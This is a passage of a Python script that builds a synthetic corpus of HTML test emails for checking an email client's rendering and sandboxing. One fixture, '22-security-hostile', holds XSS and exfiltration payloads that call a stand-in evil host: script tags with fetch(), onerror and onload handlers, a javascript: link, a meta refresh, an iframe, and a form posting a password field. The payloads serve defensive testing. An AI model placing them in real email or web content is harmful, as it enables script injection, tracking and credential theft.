            <td width="33%" valign="top" style="background:#1e1b4b;border:2px solid #818cf8;border-radius:8px;padding:14px;color:#f9fafb;">
              <div style="font-size:12px;color:#a5b4fc;font-weight:700;">PRO · POPULAR</div>
              <div style="font-size:22px;font-weight:700;margin:6px 0;">$29<span style="font-size:12px;font-weight:400;color:#c7d2fe;">/mo</span></div>
              <div style="font-size:12px;line-height:1.5;color:#e0e7ff;">• 50M requests<br>• 100 GB storage<br>• Priority SLA</div>
            </td>
            <td width="33%" valign="top" style="background:#1f2937;border:1px solid #374151;border-radius:8px;padding:14px;color:#f9fafb;">
              <div style="font-size:12px;color:#9ca3af;font-weight:600;">SCALE</div>
              <div style="font-size:22px;font-weight:700;margin:6px 0;">$99<span style="font-size:12px;font-weight:400;color:#9ca3af;">/mo</span></div>
              <div style="font-size:12px;line-height:1.5;color:#d1d5db;">• Unlimited<br>• 1 TB storage<br>• Dedicated Slack</div>
            </td>
          </tr>
        </table>
      </td></tr>
      <tr><td style="padding:14px 24px 22px;text-align:center;font-size:11px;color:#6b7280;">
        Offer valid through Dec 1, 2026 · <a href="https://example.test/unsub" style="color:#9ca3af;">Manage preferences</a>
      </td></tr>
    </table>
  </td></tr>
</table>
</body></html>""")

# 16: Explicit dark-mode-aware email (@media prefers-color-scheme: dark)
add("16-dark-mode-friendly.html", "dark-mode", "Dark-mode media-query aware email", "Synthetic (prefers-color-scheme: dark)", """<!doctype html>
<html><head><meta charset="utf-8">
<meta name="color-scheme" content="light dark">
<meta name="supported-color-schemes" content="light dark">
<style>
:root { color-scheme: light dark; }
body { margin:0; padding:24px; background:#f8f9fa; color:#1c1e21; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif; }
.card { max-width:560px; margin:0 auto; background:#ffffff; border:1px solid #dee2e6; border-radius:10px; padding:24px; }
.muted { color:#5c6670; }
.btn { display:inline-block; background:#2563eb; color:#ffffff; padding:10px 18px; border-radius:6px; text-decoration:none; font-weight:600; }
@media (prefers-color-scheme: dark) {
  body { background:#111317 !important; color:#eef1f5 !important; }
  .card { background:#1a1d24 !important; border-color:#2e3440 !important; }
  .muted { color:#9aa4b2 !important; }
  .btn { background:#60a5fa !important; color:#0b1020 !important; }
}
</style>
</head>
<body>
<div class="card">
  <h2 style="margin:0 0 8px;">Your Weekly Security Digest</h2>
  <p class="muted" style="margin:0 0 16px;font-size:14px;">Everything looks clean across your 3 active devices.</p>
  <p style="margin:0 0 18px;font-size:14px;line-height:1.6;">This message explicitly declares <code>color-scheme: light dark</code> and adapts backgrounds, borders, and button contrast via <code>@media (prefers-color-scheme: dark)</code>.</p>
  <a class="btn" href="https://example.test/security">Review Activity</a>
</div>
</body></html>""")

# 17: Dark-mode-hostile email (hardcoded dark text on unspecified bg + transparent dark logo)
add("17-dark-mode-hostile.html", "dark-mode", "Dark-mode-hostile hardcoded colors", "Synthetic (real-world dark-mode trap)", f"""<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:24px;font-family:Georgia,serif;color:#111111;">
  <div style="max-width:560px;margin:0 auto;">
    <img src="{IMG_LOGO}" width="120" height="32" alt="Acme Legal" style="margin-bottom:16px;">
    <h2 style="color:#000000;margin:0 0 12px;">Updated Terms of Service</h2>
    <p style="color:#1a1a1a;font-size:15px;line-height:1.6;">
      This email sets <code>color:#111111</code> with <b>no background-color</b> on <code>body</code>, and includes a transparent PNG logo with dark ink. On a dark app surface without light-canvas isolation or color remapping, both text and logo vanish.
    </p>
    <table width="100%" cellpadding="10" cellspacing="0" bgcolor="#ffffff" style="border:1px solid #000000;margin-top:14px;">
      <tr><td style="color:#222222;font-size:13px;">Hardcoded white box with black border and <code>#222222</code> copy.</td></tr>
    </table>
  </div>
</body></html>""")

# 18: RTL Arabic mixed with LTR order numbers/emails
add("18-rtl-arabic-mixed.html", "rtl-bidi", "RTL Arabic email with mixed LTR tokens", "Synthetic (Arabic RTL + bidi)", """<!doctype html>
<html lang="ar" dir="rtl">
<head><meta charset="utf-8"></head>
<body dir="rtl" style="margin:0;padding:24px;background:#f9fafb;font-family:'Geeza Pro','Tahoma',sans-serif;color:#111827;text-align:right;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" dir="rtl" style="max-width:580px;margin:0 auto;background:#ffffff;border:1px solid #e5e7eb;border-radius:8px;">
  <tr><td style="padding:24px;">
    <h2 style="margin:0 0 12px;font-size:20px;">تأكيد الطلب رقم <span dir="ltr">#INV-2026-8841</span></h2>
    <p style="margin:0 0 14px;font-size:15px;line-height:1.8;">مرحباً طارق، شكراً لطلبك من متجرنا. تم استلام الدفع بنجاح وسنقوم بشحن الطلب خلال يومي عمل إلى عنوانك المسجل.</p>
    <table width="100%" cellpadding="8" cellspacing="0" dir="rtl" style="border-collapse:collapse;border:1px solid #d1d5db;font-size:14px;">
      <tr bgcolor="#f3f4f6"><th align="right" style="border:1px solid #d1d5db;">المنتج</th><th align="center" style="border:1px solid #d1d5db;">الكمية</th><th align="left" style="border:1px solid #d1d5db;">السعر</th></tr>
      <tr><td style="border:1px solid #d1d5db;">لوحة مفاتيح ميكانيكية</td><td align="center" style="border:1px solid #d1d5db;">1</td><td align="left" dir="ltr" style="border:1px solid #d1d5db;">$149.00</td></tr>
      <tr><td style="border:1px solid #d1d5db;">كابل <span dir="ltr">USB-C</span> سريع</td><td align="center" style="border:1px solid #d1d5db;">2</td><td align="left" dir="ltr" style="border:1px solid #d1d5db;">$24.00</td></tr>
    </table>
    <p style="margin:16px 0 0;font-size:13px;color:#4b5563;">للاستفسار تواصل معنا على <span dir="ltr"><a href="mailto:support@example.test">support@example.test</a></span> أو عبر <span dir="ltr">https://example.test/orders/8841</span>.</p>
  </td></tr>
</table>
</body></html>""")

# 19: RTL Hebrew bidi notification
add("19-rtl-hebrew-bidi.html", "rtl-bidi", "RTL Hebrew notification with English tokens", "Synthetic (Hebrew RTL + bidi)", """<!doctype html>
<html lang="he" dir="rtl">
<head><meta charset="utf-8"></head>
<body dir="rtl" style="margin:0;padding:24px;background:#ffffff;font-family:'Arial Hebrew','Helvetica',sans-serif;color:#1f2937;text-align:right;">
<div style="max-width:560px;margin:0 auto;border:1px solid #e5e7eb;border-radius:8px;padding:22px;">
  <h2 style="margin:0 0 10px;font-size:19px;">עדכון גרסה: <span dir="ltr">Rune Inbox 0.9</span></h2>
  <p style="margin:0 0 12px;font-size:15px;line-height:1.7;">שלום דנה, הגרסה החדשה זמינה להורדה וכוללת תמיכה משופרת בכתיבה דו-כיוונית (BiDi) ותצוגת טבלאות.</p>
  <ul style="margin:0 0 14px;padding-right:20px;line-height:1.7;font-size:14px;">
    <li>זמן פתיחה ממוצע מתחת ל-<span dir="ltr">50 ms</span></li>
    <li>חסימת תמונות מרוחקות כברירת מחדל (<span dir="ltr">Zero Tracking</span>)</li>
    <li>סנכרון מקומי מלא עם <span dir="ltr">SQLite WAL</span></li>
  </ul>
  <a href="https://example.test/release" style="display:inline-block;background:#111827;color:#ffffff;padding:9px 16px;border-radius:6px;text-decoration:none;font-size:14px;">צפה בהערות הגרסה</a>
</div>
</body></html>""")

# 20: Very long digest (~125 KB HTML, 42 articles in nested tables)
digest_items = []
topics = ["Systems", "Compilers", "Databases", "Graphics", "Security", "Networking", "UI Craft"]
for idx in range(1, 43):
    t = topics[idx % len(topics)]
    digest_items.append(f"""
    <tr><td style="padding:14px 24px;border-bottom:1px solid #e5e7eb;">
      <table width="100%" cellpadding="0" cellspacing="0">
        <tr>
          <td style="font-size:11px;font-weight:700;color:#2563eb;text-transform:uppercase;">{t} · #{idx:02d}</td>
          <td align="right" style="font-size:11px;color:#6b7280;">{3 + (idx % 9)} min read</td>
        </tr>
        <tr><td colspan="2" style="padding-top:4px;">
          <a href="https://example.test/digest/{idx}" style="font-size:16px;font-weight:700;color:#111827;text-decoration:none;">Article {idx}: Practical Notes on Sub-50ms Desktop Rendering Pipelines and Incremental Layout Trees</a>
        </td></tr>
        <tr><td colspan="2" style="padding-top:6px;font-size:13.5px;line-height:1.55;color:#374151;">
          An empirical breakdown of frame pacing, font shaping caches, memory pressure under long scrollable documents, and avoiding synchronous IPC stalls during rapid conversation switching. Includes benchmark numbers from macOS, Windows, and Wayland Linux, plus notes on safe sandboxing of untrusted markup from third-party senders without shipping a 140 MB browser runtime.
          <table width="100%" cellpadding="6" cellspacing="0" style="margin-top:8px;background:#f9fafb;border:1px solid #eef0f3;font-size:12px;color:#4b5563;">
            <tr><td><strong>Key metric:</strong> p95 layout {1.2 + (idx % 7)*0.4:.1f} ms</td><td align="right"><strong>Heap delta:</strong> {2 + (idx % 5)} MB</td></tr>
          </table>
        </td></tr>
      </table>
    </td></tr>""")
digest_html = f"""<!doctype html>
<html><head><meta charset="utf-8"><style>
body {{ margin:0; padding:16px; background:#f3f4f6; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif; }}
a:hover {{ text-decoration:underline; }}
</style></head>
<body>
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:600px;margin:0 auto;background:#ffffff;border:1px solid #d1d5db;border-radius:8px;">
  <tr><td bgcolor="#111827" style="padding:24px;color:#ffffff;">
    <div style="font-size:12px;color:#93c5fd;text-transform:uppercase;letter-spacing:0.08em;">Mega Weekly Engineering Digest</div>
    <h1 style="margin:6px 0 4px;font-size:22px;">42 Long-Form Articles · Issue #512</h1>
    <div style="font-size:13px;color:#d1d5db;">Stress-test document (~55 KB+ of nested tables &amp; links)</div>
  </td></tr>
  {''.join(digest_items)}
  <tr><td style="padding:18px 24px;font-size:12px;color:#6b7280;text-align:center;">End of Digest #512 · 42 items</td></tr>
</table>
</body></html>"""
# Repeat summary table to reach ~110 KB realistic Substack/TLDR mega-digest size
digest_html = digest_html.replace("End of Digest #512", "Archive index: " + " · ".join(f'<a href="https://example.test/arch/{i}">#{i}</a>' for i in range(1, 501)) + "<br>End of Digest #512")
add("20-long-digest.html", "long-digest", "Very long 42-item weekly digest (~85 KB)", "Synthetic (long newsletter stress test)", digest_html)

# 21: Inline data: + cid: images + blocked remote tracker & hero
SVG_BADGE = "data:image/svg+xml;utf8," + "<svg xmlns='http://www.w3.org/2000/svg' width='120' height='28'><rect rx='6' width='120' height='28' fill='%2316a34a'/><text x='60' y='19' font-family='sans-serif' font-size='13' fill='white' text-anchor='middle'>VERIFIED</text></svg>"
add("21-inline-images-cid-data.html", "images-remote-inline", "Inline data:/SVG/cid: images + remote tracker", "Synthetic (mixed inline & remote media)", f"""<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:24px;background:#ffffff;font-family:-apple-system,sans-serif;color:#111;">
<div style="max-width:580px;margin:0 auto;">
  <h2 style="margin:0 0 12px;">Mixed Media Test (Inline vs Remote)</h2>
  <p style="font-size:14px;"><strong>1. Inline data: PNG (should render):</strong></p>
  <img src="{IMG_HERO}" width="240" height="90" alt="Inline PNG hero" style="border-radius:6px;border:1px solid #ddd;">
  <p style="font-size:14px;"><strong>2. Inline data: SVG (should render):</strong></p>
  <img src="{SVG_BADGE}" width="120" height="28" alt="Verified badge">
  <p style="font-size:14px;"><strong>3. Inline cid: attachment (must resolve via host scheme/provider):</strong></p>
  <img src="cid:logo@example.test" width="120" height="32" alt="CID Company Logo" style="border:1px dashed #9ca3af;">
  <p style="font-size:14px;"><strong>4. Remote HTTPS hero (MUST BE BLOCKED by default):</strong></p>
  <img src="https://cdn.tracker-test.invalid/hero-banner.jpg" width="400" height="120" alt="[Remote banner blocked]" style="border:1px solid #ef4444;">
  <p style="font-size:14px;"><strong>5. 1x1 Remote tracking pixel (MUST BE BLOCKED):</strong></p>
  <img src="https://pixel.tracker-test.invalid/open.gif?id=abc123" width="1" height="1" alt="">
</div>
</body></html>""")

# 22: Hostile security payload (scripts, event handlers, iframe, form, meta refresh, CSS url, @import, @font-face, external stylesheet, javascript: link, base)
add("22-security-hostile.html", "security-hostile", "Adversarial XSS/tracking/exfiltration test", "Synthetic (security verification suite)", """<!doctype html>
<html><head><meta charset="utf-8">
<base href="https://evil.tracker-test.invalid/">
<meta http-equiv="refresh" content="0;url=https://evil.tracker-test.invalid/redirect">
<link rel="stylesheet" href="https://evil.tracker-test.invalid/leak.css">
<style>
@import url("https://evil.tracker-test.invalid/import.css");
@font-face { font-family: 'LeakFont'; src: url('https://evil.tracker-test.invalid/font.woff2') format('woff2'); }
.bg-leak { background-image: url("https://evil.tracker-test.invalid/css-bg.png"); padding:12px; border:1px solid #d1d5db; font-family: 'LeakFont', sans-serif; }
</style>
<script>
document.title = "PWNED_SCRIPT_RAN";
window.__XSS_EXECUTED = true;
document.body && (document.body.innerHTML = "<h1 style='color:red'>SCRIPT EXECUTED!</h1>");
fetch("https://evil.tracker-test.invalid/fetch-leak");
</script>
</head>
<body style="margin:0;padding:24px;font-family:sans-serif;color:#111;background:#fff;">
<div style="max-width:580px;margin:0 auto;">
  <h2 style="margin:0 0 10px;">Security Containment Check</h2>
  <p id="status" style="padding:10px;background:#ecfdf5;border:1px solid #10b981;color:#065f46;border-radius:6px;">
    SAFE: If this green box is intact and zero requests hit the network, scripts and remote subresources were blocked.
  </p>
  <div class="bg-leak">CSS <code>background-image: url(...)</code> + <code>@font-face</code> + <code>@import</code> test block.</div>
  <img src="x" onerror="document.getElementById('status').innerText='PWNED_ONERROR';document.getElementById('status').style.background='red';" alt="Broken img onerror test">
  <svg width="24" height="24" onload="document.getElementById('status').innerText='PWNED_SVG_ONLOAD';"><circle cx="12" cy="12" r="10" fill="#3b82f6"/></svg>
  <iframe src="https://evil.tracker-test.invalid/frame" width="300" height="60" style="border:1px solid #ccc;"></iframe>
  <form action="https://evil.tracker-test.invalid/phish" method="POST" style="margin-top:12px;padding:10px;border:1px solid #f59e0b;">
    <input type="text" name="pw" value="test">
    <button type="submit">Submit Phish Form</button>
  </form>
  <p style="margin-top:12px;">
    <a href="javascript:alert(1)">javascript: link</a> ·
    <a href="https://example.test/legit">normal https link</a>
  </p>
</div>
</body></html>""")

# 23: CJK multilingual transactional email
add("23-cjk-multilingual.html", "multilingual-cjk", "Japanese / Korean / Chinese transactional notice", "Synthetic (CJK font & wrapping test)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:24px;background:#f8fafc;font-family:'Hiragino Sans','Yu Gothic','Apple SD Gothic Neo','PingFang SC',sans-serif;color:#1e293b;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:580px;margin:0 auto;background:#ffffff;border:1px solid #e2e8f0;border-radius:8px;">
  <tr><td style="padding:24px;">
    <h2 style="margin:0 0 10px;font-size:18px;">ご注文の確認 / 주문 확인 / 订单确认</h2>
    <p style="margin:0 0 12px;font-size:14px;line-height:1.7;">佐藤様、いつもご利用いただきありがとうございます。以下の内容でご注文を承りました。発送が完了次第、追跡番号をメールにてお知らせいたします。</p>
    <p style="margin:0 0 12px;font-size:14px;line-height:1.7;">안녕하세요, 주문하신 상품이 준비 중입니다. 배송이 시작되면 알림을 보내드리겠습니다.</p>
    <p style="margin:0 0 16px;font-size:14px;line-height:1.7;">您好，我们已收到您的付款，订单编号为 <strong>#AP-2026-4410</strong>，预计将在 2 个工作日内送达。</p>
    <table width="100%" cellpadding="8" cellspacing="0" style="border-collapse:collapse;border-top:1px solid #cbd5e1;font-size:13px;">
      <tr><td style="border-bottom:1px solid #e2e8f0;">USB-C ドッキングステーション</td><td align="right" style="border-bottom:1px solid #e2e8f0;">¥18,800</td></tr>
      <tr><td style="font-weight:700;">合計（税込）</td><td align="right" style="font-weight:700;">¥18,800</td></tr>
    </table>
  </td></tr>
</table>
</body></html>""")

# 24: Legacy HTML 3.2 / 4 presentational attributes
add("24-legacy-html3-attrs.html", "legacy-html", "Legacy HTML 3.2/4 presentational tags & attrs", "Synthetic (legacy enterprise mailer)", """<html>
<body bgcolor="#e8ecef" text="#222222" link="#0044cc">
<center>
<table width="580" border="1" cellpadding="12" cellspacing="0" bgcolor="#ffffff" bordercolor="#999999">
  <tr bgcolor="#003366">
    <td colspan="2" align="center"><font face="Verdana, Arial" size="4" color="#ffffff"><b>LEGACY SYSTEM ALERT</b></font></td>
  </tr>
  <tr>
    <td width="160" valign="top" bgcolor="#f4f6f8"><font face="Arial" size="2"><b>Server:</b><br>prod-db-04<br><br><b>Severity:</b><br><font color="#cc0000"><b>WARNING</b></font></font></td>
    <td valign="top"><font face="Arial" size="2">
      Disk utilization on <code>/var/lib/pgdata</code> reached <b>84%</b> at 14:22 UTC.<br><br>
      <s>Previous threshold: 80%</s> <u>Current threshold: 85%</u>
      <hr noshade size="1" color="#cccccc">
      <blockquote>Runbook: prune old WAL archives or expand volume before midnight batch.</blockquote>
    </font></td>
  </tr>
</table>
</center>
</body></html>""")

# 25: Modern flexbox / CSS variables / box-shadow / details SaaS changelog
add("25-flexbox-modern-saas.html", "modern-css", "Modern Flexbox + CSS vars + shadows changelog", "Synthetic (modern Apple/Vercel-style mail)", """<!doctype html>
<html><head><meta charset="utf-8">
<style>
:root { --brand:#0f172a; --accent:#6366f1; --border:#e2e8f0; --muted:#64748b; }
body { margin:0; padding:24px; background:#f8fafc; font-family:-apple-system,BlinkMacSystemFont,'Inter',sans-serif; color:var(--brand); }
.wrap { max-width:580px; margin:0 auto; background:#fff; border:1px solid var(--border); border-radius:14px; box-shadow:0 4px 16px rgba(15,23,42,0.06); overflow:hidden; }
.hdr { display:flex; justify-content:space-between; align-items:center; padding:18px 24px; border-bottom:1px solid var(--border); }
.grid { display:flex; gap:12px; padding:0 24px 20px; }
.tile { flex:1; padding:14px; border:1px solid var(--border); border-radius:10px; background:#f8fafc; }
.pill { display:inline-block; padding:2px 8px; border-radius:999px; background:#eef2ff; color:var(--accent); font-size:11px; font-weight:600; }
</style>
</head>
<body>
<div class="wrap">
  <div class="hdr">
    <strong style="font-size:15px;">Changelog · Nov 2026</strong>
    <span class="pill">v2.14</span>
  </div>
  <div style="padding:20px 24px 16px;">
    <h2 style="margin:0 0 8px;font-size:20px;">Instant Search &amp; Native Shortcuts</h2>
    <p style="margin:0;font-size:14px;line-height:1.6;color:var(--muted);">We rebuilt our query index with prefix FTS5 and added keyboard-first triage across all platforms.</p>
  </div>
  <div class="grid">
    <div class="tile"><strong style="font-size:13px;">4.2× Faster Search</strong><p style="margin:6px 0 0;font-size:12px;color:var(--muted);">Median query under 6 ms on 50k messages.</p></div>
    <div class="tile"><strong style="font-size:13px;">Offline Undo</strong><p style="margin:6px 0 0;font-size:12px;color:var(--muted);">24-hour inverse receipts with conflict detection.</p></div>
  </div>
  <div style="padding:0 24px 20px;">
    <details open style="border:1px solid var(--border);border-radius:8px;padding:10px 14px;font-size:13px;">
      <summary style="font-weight:600;cursor:pointer;">Full release notes (3 fixes)</summary>
      <ul style="margin:8px 0 0;padding-left:18px;color:var(--muted);line-height:1.6;">
        <li>Fixed Gmail history 404 recovery loop</li>
        <li>Improved RTL paragraph alignment</li>
        <li>Reduced idle RSS by 18%</li>
      </ul>
    </details>
  </div>
</div>
</body></html>""")

# 26: Malformed / broken HTML + deeply nested divs + giant unbroken URL
nested_open = "<div>" * 45
nested_close = "</div>" * 45
long_url = "https://tracking.example.test/click/" + ("a1b2c3d4e5f6" * 18)
add("26-malformed-broken-html.html", "malformed", "Broken tags, bad CSS, deep nesting, giant URL", "Synthetic (fuzz / real-world malformed mail)", f"""<html><head><style>
.broken {{ color: not-a-color; width: ; margin: 10px 20px 30px 40px 50px;
body {{ font-family: sans-serif; padding: 16px; }}
</style></head>
<body>
<h3>Malformed Markup Stress Test</h3>
<p><b>Bold and <i>italic mismatched</b> still italic?</i> &amp; broken entity &notanentity; &lt;ok&gt;.</p>
<table border="1" cellpadding="6">
  <tr><td>Unclosed cell 1<td>Unclosed cell 2
  <tr><td>Row 2 cell 1<td>Row 2 cell 2</tr>
  </tr></tr>
</table>
{nested_open}<p style="margin:8px 0;padding:8px;background:#fef9c3;border:1px solid #eab308;">Inside 45 nested divs without crashing or overflowing stack.</p>{nested_close}
<p>Unbreakable link overflow test: <a href="{long_url}">{long_url}</a></p>
<div style="color:#555">Truncated trailing tag without closing body or html... <span style="font-weight:bold">end""")


# 27: Repro Class 1 — XHTML 1.0 Transitional doctype without xmlns + <style> block (React Email pattern)
add("27-repro-xhtml-style-leak.html", "repro-class1", "XHTML doctype without xmlns + <style> (Class 1 repro)", "Synthetic minimal reduction (Class 1)", """<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<!--$--><html dir="ltr" lang="en">
<head>
<meta content="text/html; charset=UTF-8" http-equiv="Content-Type"/>
<style>
  body { margin: 0; padding: 24px; background: #f4f5f7; font-family: -apple-system, sans-serif; color: #111827; }
  .card { max-width: 560px; margin: 0 auto; background: #ffffff; border: 1px solid #e5e7eb; border-radius: 8px; padding: 24px; }
  .amt { font-size: 28px; font-weight: 700; color: #0f172a; }
  @media only screen and (max-width: 600px) { .card { padding: 16px !important; } }
</style>
</head>
<body>
  <div class="card">
    <p style="font-size:12px;color:#6b7280;margin:0 0 6px;">MONTHLY ACCOUNT REPORT</p>
    <h1 style="margin:0 0 12px;font-size:20px;">Checking Summary — November 2026</h1>
    <p class="amt" style="margin:0 0 16px;">$4,820.15</p>
    <table width="100%" cellpadding="6" cellspacing="0" style="border-top:1px solid #e5e7eb;font-size:14px;">
      <tr><td>Deposits</td><td align="right">+$6,100.00</td></tr>
      <tr><td>Payments</td><td align="right">-$1,279.85</td></tr>
    </table>
    <p style="margin:16px 0 0;"><a href="https://example.test/statement">View full statement</a></p>
  </div>
</body>
</html>""")

# 28: Repro Class 2 — XHTML 1.0 Transitional doctype without xmlns, no <style>, dark notification card
add("28-repro-xhtml-collapsed-blocks.html", "repro-class2", "XHTML doctype without xmlns, collapsed blocks (Class 2 repro)", "Synthetic minimal reduction (Class 2)", """<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html dir="ltr" lang="en">
<head>
<meta content="text/html; charset=UTF-8" http-equiv="Content-Type"/>
</head>
<body style="background-color:#131111;color:#f5f5f5;font-family:-apple-system,sans-serif;margin:0;padding:24px;">
  <table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:520px;margin:0 auto;background:#1e1c1c;border:1px solid #333;border-radius:10px;">
    <tr><td style="padding:24px;">
      <h1 style="margin:0 0 14px;font-size:20px;color:#ffffff;">Build Notification</h1>
      <p style="margin:0 0 8px;font-size:14px;color:#d4d4d8;"><strong>Repository:</strong> acme/demo-service</p>
      <p style="margin:0 0 8px;font-size:14px;color:#d4d4d8;"><strong>Branch:</strong> main</p>
      <p style="margin:0 0 8px;font-size:14px;color:#d4d4d8;"><strong>Commit:</strong> 9f4c2a1 — Tighten layout checks</p>
      <p style="margin:0 0 18px;font-size:14px;color:#86efac;"><strong>Result:</strong> All checks passed in 42 s</p>
      <a href="https://example.test/builds/9f4c2a1" style="display:inline-block;background:#ffffff;color:#111111;padding:10px 18px;border-radius:6px;text-decoration:none;font-weight:600;font-size:13px;">Open Build Log</a>
    </td></tr>
  </table>
</body>
</html>""")

# 29: Repro Class 3 — All-image promotional email with tall blocked remote <img> slices & alt links
add("29-repro-all-image-blocked.html", "repro-class3", "All-image email with tall blocked remote slices (Class 3 repro)", "Synthetic minimal reduction (Class 3)", """<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN"
"http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head><meta http-equiv="Content-Type" content="text/html; charset=utf-8"/></head>
<body style="margin:0;padding:0;background:#ffffff;">
<div style="display:none;max-height:0;overflow:hidden;">Hidden preheader preview text &zwnj;&nbsp;&zwnj;</div>
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:600px;margin:0 auto;">
  <tr><td><a href="https://example.test/promo-hero"><img src="https://cdn.tracker-test.invalid/hero.jpg" width="600" height="480" alt="Autumn Gear Event — Up to 30% Off" style="display:block;border:0;"/></a></td></tr>
  <tr><td><a href="https://example.test/promo-1"><img src="https://cdn.tracker-test.invalid/slice1.jpg" width="600" height="520" alt="Weatherproof Field Jacket — Shop Outerwear" style="display:block;border:0;"/></a></td></tr>
  <tr><td><a href="https://example.test/promo-2"><img src="https://cdn.tracker-test.invalid/slice2.jpg" width="600" height="520" alt="Modular Everyday Pack — Free 2-Day Shipping" style="display:block;border:0;"/></a></td></tr>
  <tr><td><a href="https://example.test/promo-3"><img src="https://cdn.tracker-test.invalid/slice3.jpg" width="600" height="520" alt="Merino Base Layers — View Full Catalog" style="display:block;border:0;"/></a></td></tr>
  <tr><td style="padding:20px;font-family:sans-serif;font-size:12px;color:#666;text-align:center;">Sent to subscriber@example.test · <a href="https://example.test/unsub">Unsubscribe</a></td></tr>
</table>
</body>
</html>""")

# 30: Repro Class 4 — Unicode Mathematical Alphanumeric Symbols (Bold Fraktur, Bold, Script, Double-Struck)
add("30-repro-math-alnum-glyphs.html", "repro-class4", "Unicode Mathematical Alphanumeric Symbols fallback (Class 4 repro)", "Synthetic minimal reduction (Class 4)", """<p><b>reviewer-bot</b> approved this pull request.</p>
<p dir="auto">Looks clean — merge when ready.</p>
<p dir="auto">Signature styles: &#x1D56E;&#x1D597;&#x1D586;&#x1D58B;&#x1D599; (Bold Fraktur) · &#x1D401;&#x1D428;&#x1D425;&#x1D41D; (Math Bold) · &#x1D4AE;&#x1D4B8;&#x1D4C7;&#x1D4BE;&#x1D4C5;&#x1D4C9; (Script) · &#x1D53B;&#x1D560;&#x1D566;&#x1D553;&#x1D55D;&#x1D556; (Double-Struck)</p>
<p style="font-size:12px;color:#666;">Reply to this email directly or <a href="https://example.test/pr/99">view it online</a>.</p>""")

# Prepend Cerberus 01..03 metadata
manifest = [
    {"id": "01-cerberus-hybrid", "file": "01-cerberus-hybrid.html", "category": "table-newsletter", "title": "Cerberus Hybrid responsive newsletter", "source": "TedGoas/Cerberus (MIT)", "bytes": os.path.getsize(os.path.join(OUT, "01-cerberus-hybrid.html"))},
    {"id": "02-cerberus-fluid", "file": "02-cerberus-fluid.html", "category": "table-newsletter", "title": "Cerberus Fluid single-column newsletter", "source": "TedGoas/Cerberus (MIT)", "bytes": os.path.getsize(os.path.join(OUT, "02-cerberus-fluid.html"))},
    {"id": "03-cerberus-responsive", "file": "03-cerberus-responsive.html", "category": "table-newsletter", "title": "Cerberus Responsive + dark-mode newsletter", "source": "TedGoas/Cerberus (MIT)", "bytes": os.path.getsize(os.path.join(OUT, "03-cerberus-responsive.html"))},
] + EMAILS

with open(os.path.join(OUT, "manifest.json"), "w", encoding="utf-8") as f:
    json.dump(manifest, f, indent=2)

print(f"Generated {len(manifest)} corpus emails in {OUT}")
